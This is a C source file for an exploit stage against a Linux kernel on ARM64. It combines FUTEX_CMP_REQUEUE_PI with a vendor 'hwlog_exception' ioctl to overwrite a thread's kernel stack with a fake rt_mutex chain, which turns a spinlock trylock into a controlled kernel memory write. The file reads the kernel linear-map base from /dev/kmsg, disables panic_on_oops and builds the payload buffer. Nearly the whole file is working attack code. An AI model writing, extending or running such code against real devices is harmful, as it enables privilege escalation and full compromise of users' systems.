/* Self-consistent fake rt_mutex that makes the two-level walk complete cleanly.
 *
 * The kernel, given waiter->lock = A, does:
 *
 *     x24 = *(u64 *)(A + 0x10)
 *     x0  = *(u64 *)(x24 + 0x38)
 *     _raw_spin_trylock(x0)
 *
 * We need both hops to land inside memory we control.  The carrier already
 * overwrites 1288 bytes of T's own kernel stack at buffer offset 0x380 (the dead
 * waiter).  So put everything in that same buffer:
 *
 *     S        = T's kernel stack base              (predicted/leaked)
 *     B        = S + 0x3870                         buffer start
 *     A        = B                                  -> waiter->lock
 *     *(A+0x10)= T2 = S + 0x3a00                    still inside the buffer
 *     *(T2+0x38)= A                                 closes the chain
 *
 * So x0 == A, and `_raw_spin_trylock(A)` reads the 4 bytes at B, which we also
 * wrote: if they are a "palindrome halfword" (hi16 == lo16) the kernel writes
 * back  old + 0x10000000  into B+0.  That is a real, controlled 4-byte write at
 * an address of our choosing -- and by moving A we choose where.
 *
 * This tool builds the buffer given S, and optionally runs the walk so the
 * result can be observed.
 */
#define _GNU_SOURCE
#include <errno.h>
#include <fcntl.h>
#include <linux/futex.h>
#include <pthread.h>
#include <sched.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/ioctl.h>
#include <sys/mman.h>
#include <sys/stat.h>
#include <sys/syscall.h>
#include <sys/sysmacros.h>
#include <time.h>
#include <unistd.h>

#ifndef SCHED_NORMAL
#define SCHED_NORMAL 0
#endif

#define EREC_WRITE_EVENT 0xad01

/* Buffer geometry: the carrier writes 1288 bytes starting at stack+0x3870. */
#define BUF_BASE_OFF 0x3870u
#define WAITER_OFF   0x380u       /* waiter sits at stack+0x3bf0 */
#define BUF_LEN      1288u

static long futex6(uint32_t *u, int op, uint32_t v, void *t, uint32_t *u2, uint32_t v3)
{ return syscall(__NR_futex, u, op, v, t, u2, v3); }

static uint32_t *inner, *park, *target;
static volatile int g_tid, g_ready, g_go, g_did_ioctl;
static int g_fd = -1;
static unsigned char g_buf[BUF_LEN] __attribute__((aligned(64)));
static uint64_t g_spin_val;

static void *thread_owner(void *p)
{
    (void)p;
    *target = 0;
    futex6(target, FUTEX_LOCK_PI, 0, NULL, NULL, 0);
    usleep(20000);
    futex6(inner, FUTEX_LOCK_PI, 0, NULL, NULL, 0);
    return NULL;
}

static void *thread_T(void *p)
{
    (void)p;
    g_tid = (int)syscall(__NR_gettid);
    *inner = 0;
    futex6(inner, FUTEX_LOCK_PI, 0, NULL, NULL, 0);
    g_ready = 1;

    struct timespec ts;
    clock_gettime(CLOCK_REALTIME, &ts);
    ts.tv_sec += 1;
    futex6(park, FUTEX_WAIT_REQUEUE_PI | FUTEX_CLOCK_REALTIME, 0, &ts, target, 0);

    while (!g_go) __asm__ __volatile__("yield" ::: "memory");
    ioctl(g_fd, EREC_WRITE_EVENT, g_buf);
    g_did_ioctl = 1;
    for (;;) __asm__ __volatile__("yield" ::: "memory");
    return NULL;
}


/* Read the linear-map base from the kernel's own boot banner.
 *
 * Same technique as mm_reclaim_probe: /proc/kmsg is unavailable but /dev/kmsg is
 * not, and nokaslr-free boots relocate the linear map, so the base has to come
 * from the kernel rather than from a compile-time constant.
 */
static uint64_t linear_base(void)
{
    int fd = open("/dev/kmsg", O_RDONLY | O_NONBLOCK);
    if (fd < 0)
        return 0;
    char buf[4096];
    uint64_t base = 0;
    static const char tag[] = "memory  : 0x";
    /* /dev/kmsg returns one record per read() and returns EAGAIN once the
     * current end is reached -- but records can also arrive while we scan, so a
     * bounded number of EAGAIN retries is needed, not a single one.  The
     * "memory  :" line is very early in the buffer (record ~36 here), so a
     * couple hundred retries is plenty. */
    int eagain = 0;
    for (int i = 0; i < 400000 && eagain < 4000; i++) {
        ssize_t n = read(fd, buf, sizeof buf - 1);
        if (n <= 0) {
            if (errno == EAGAIN) { eagain++; usleep(200); continue; }
            break;
        }
        eagain = 0;
        buf[n] = 0;
        char *p = strstr(buf, tag);
        if (p) { base = strtoull(p + sizeof(tag) - 1, NULL, 16); break; }
    }
    close(fd);
    return base;
}

/* Build the buffer for a given stack base.  Returns the A we chose. */
static uint64_t build(uint64_t stack_base)
{
    uint64_t B  = stack_base + BUF_BASE_OFF;      /* buffer start  */
    uint64_t A  = B;                              /* waiter->lock  */
    uint64_t T2 = stack_base + 0x3a00;            /* inside buffer */

    memset(g_buf, 0, sizeof g_buf);

    /* hop 1 target: *(A+0x10) = T2  -> offset (A+0x10)-B = 0x10 */
    *(uint64_t *)(g_buf + 0x10) = T2;

    /* hop 2 target: *(T2+0x38) = A -> offset (T2+0x38)-B = 0x1c8 */
    *(uint64_t *)(g_buf + 0x1c8) = A;

    /* spinlock word at A: make it a palindrome halfword so trylock writes */
    *(uint32_t *)(g_buf + 0x00) = (uint32_t)g_spin_val;

    /* the dead waiter's own lock field */
    *(uint64_t *)(g_buf + WAITER_OFF + 0x38) = A;
    /* a plausible prio so the walk does not bail early */
    *(uint32_t *)(g_buf + WAITER_OFF + 0x40) = 139;

    printf("[sm] S=%#llx B=%#llx A=%#llx T2=%#llx spin=%#x\n",
           (unsigned long long)stack_base, (unsigned long long)B,
           (unsigned long long)A, (unsigned long long)T2,
           (uint32_t)g_spin_val);
    return A;
}

int main(int argc, char **argv)
{
    setvbuf(stdout, NULL, _IONBF, 0);
    if (argc < 2) {
        printf("usage: %s <stack-base> [spin-value]\n", argv[0]);
        return 2;
    }
    uint64_t sb;
    if (!strncmp(argv[1], "off:", 4)) {
        uint64_t lb = linear_base();
        if (!lb) { printf("[sm] cannot read linear base from /dev/kmsg\n"); return 1; }
        sb = lb + strtoull(argv[1] + 4, NULL, 0);
        printf("[sm] linear_base=%#llx + offset %s => S=%#llx\n",
               (unsigned long long)lb, argv[1] + 4, (unsigned long long)sb);
    } else {
        sb = strtoull(argv[1], NULL, 0);
    }
    g_spin_val = (argc > 2) ? strtoull(argv[2], NULL, 0) : 0;

    int sfd = open("/proc/sys/kernel/panic_on_oops", O_WRONLY);
    if (sfd >= 0) { write(sfd, "0\n", 2); close(sfd); }

    build(sb);

    void *pg = mmap(NULL, 4096, PROT_READ|PROT_WRITE, MAP_SHARED|MAP_ANONYMOUS, -1, 0);
    inner = pg; park = inner + 1; target = inner + 2;

    FILE *f = fopen("/proc/misc", "r");
    int minor = -1;
    if (f) { char l[256]; while (fgets(l, sizeof l, f))
             if (strstr(l, "hwlog_exception")) sscanf(l, "%d", &minor); fclose(f); }
    if (minor < 0) { printf("[sm] no hwlog_exception\n"); return 1; }
    mknod("/tmp/hwlog_exc", S_IFCHR|0666, makedev(10, minor));
    g_fd = open("/tmp/hwlog_exc", O_RDWR);
    printf("[sm] fd=%d minor=%d\n", g_fd, minor);

    pthread_t t, o;
    pthread_create(&o, NULL, thread_owner, NULL);
    pthread_create(&t, NULL, thread_T, NULL);
    while (!g_ready) sched_yield();
    usleep(40000);
    long r = futex6(park, FUTEX_CMP_REQUEUE_PI, 1, (void *)1, target, *park);
    printf("[sm] requeue=%ld errno=%d\n", r, errno);

    g_go = 1;
    for (int i = 0; i < 600 && !g_did_ioctl; i++) usleep(5000);

    struct { uint32_t size, pol; uint64_t fl; int32_t nice; uint32_t prio;
             uint64_t rt, dl, per; } a;
    memset(&a, 0, sizeof a);
    a.size = sizeof a; a.pol = SCHED_NORMAL; a.nice = 19;
    long sr = syscall(__NR_sched_setattr, g_tid, &a, 0);
    printf("[sm] sched_setattr=%ld errno=%d\n", sr, errno);
    printf("[sm] COMPLETED WITHOUT FAULT\n");
    fflush(stdout);

    /* Two-phase mode: if the caller asked only for stage 1, stay alive and keep
     * reporting, so we can observe whether a task survives its own OOPS long
     * enough to run a second walk. */
    if (getenv("SM_STAGE1_ONLY") || access("/tmp/sm_stage1", F_OK) == 0) {
        printf("[sm] STAGE1 done, holding\n");
        fflush(stdout);
        for (;;) sleep(1);
    }
    for (;;) pause();
    return 0;
}
